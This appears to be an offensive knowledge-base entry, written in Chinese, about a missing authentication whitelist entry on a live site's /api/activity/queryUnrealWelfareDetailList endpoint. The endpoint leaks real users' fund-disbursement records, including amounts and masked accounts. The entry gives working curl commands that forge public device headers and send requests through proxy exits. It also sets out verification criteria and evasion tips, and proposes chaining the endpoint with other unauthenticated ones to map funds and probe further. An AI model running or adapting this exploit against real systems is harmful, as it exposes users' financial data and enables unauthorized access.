# /api/activity/queryUnrealWelfareDetailList 端点级白名单漏配：零凭据读取真实用户大额派发明细

> 同族参照：kb#798 记录同站的 `/api/activity/list` 零凭据读 35 条活动运营配置（medium）。
> 本条是**另一个叶子、另一类数据**（资金派发记录，high）：判据方法相同，但端点、数据面与定级不同，不要互相替代。

## 一句话
`GET /api/activity/queryUnrealWelfareDetailList` 落在 `/api/**` 统一鉴权过滤器的白名单之外，
零 Cookie / 零 Token 即 200 返回**真实用户的大额资金派发记录**（40 条，金额字段单笔最高 84870.22，
合计约 186 万，账号为掩码态），属端点级漏配而非整段豁免。

## 前置条件
- 无需账号 / Cookie / Authorization
- 需带前端公开可伪造的设备头族（`timestamp` / `sign` / `version` / `client-type` / `deviceVersion` / `device-id` / `lang` / `Xign`），可离线生成
- 该站直连常超时，走代理出口；HTTP/1.1 + 串行（避免并发判错）

## 复现
```bash
H=https://<target>; UA='<浏览器 UA>'
# 0) 连通性校准（先做，防把"不可达"误判成"已修复"）
curl -sk --http1.1 "$H/api/config/system" -H "User-Agent: $UA"   # 期望 200 且有业务 JSON

# 1) 命中读取（零凭据，只带公开设备头族）
curl -sk --http1.1 "$H/api/activity/queryUnrealWelfareDetailList" \
  -H "User-Agent: $UA" -H 'Accept: application/json, text/plain, */*' \
  -H "Origin: $H" -H "Referer: $H/" \
  -H 'client-type: web' -H 'lang: zh-CN' \
  -H "timestamp: $(date +%s%3N)" -H 'version: <站点版本>' \
  -H 'device-id: <32位>' -H 'sign: <32位>' -H 'Xign: <RSA(秒级时间戳)>' \
  -o body_welfare.bin -w '[%{http_code} %{size_download}B]\n'
#   期望 200 + {"code":0,"message":"操作成功","data":[ ... ],"succeed":true}
#   data[] 每条含金额字段与掩码账号

# 2) 阴性对照（最关键：证明是端点级漏配）
curl -sk --http1.1 "$H/api/activity/getActivityList" -H "User-Agent: $UA"   # 期望 86B {"code":401,...}
curl -sk --http1.1 "$H/api/activity/zzz_not_exist"   -H "User-Agent: $UA"   # 期望同 86B 401
```

## 判据
| 观察 | 含义 |
|---|---|
| 零凭据 200 + `code:0` + data[] 含金额/账号字段 | 命中，且是资金面数据 |
| 同前缀其它叶子（getActivityList / query / config / 随机假叶子）回 86B `code:401` | 统一过滤器是活的，属端点级白名单漏配 |
| 假叶子与真叶子响应字节数/md5 完全一致 | 说明该前缀整体不可达或走 SPA 兜底，结论需重做 |
| 响应恒定字节数 + md5 稳定 | 排除随机/缓存噪声，可复现 |

## 失败 / 易误判
- 直连 000 / 超时 → 站群常见，换出口再打，别直接判"关闭"。
- 只回 401「您的登录会话已过期」 → 该叶子已补鉴权（或漏配被修），本条不成立。
- 回 HTML → SPA 兜底，注意 `/api` 前缀与 Host。
- 若该站启用 ecb 加密通道，**连 401 都是密文**（86B 但 md5 不同），必须先解密再判读，否则会把 200 误判成 401。
- 设备头缺失时可能被网关挡回 401/其他错误码，先补齐头族再判。

## 影响
真实用户资金派发记录（金额 + 掩码账号）可被匿名批量读取 → 直接暴露平台资金下发规模与单个大额账户，
并可与其他未鉴权叶子（活动 id 全集、领取接口）串联，作为资金面测绘与后续越权面探测的输入。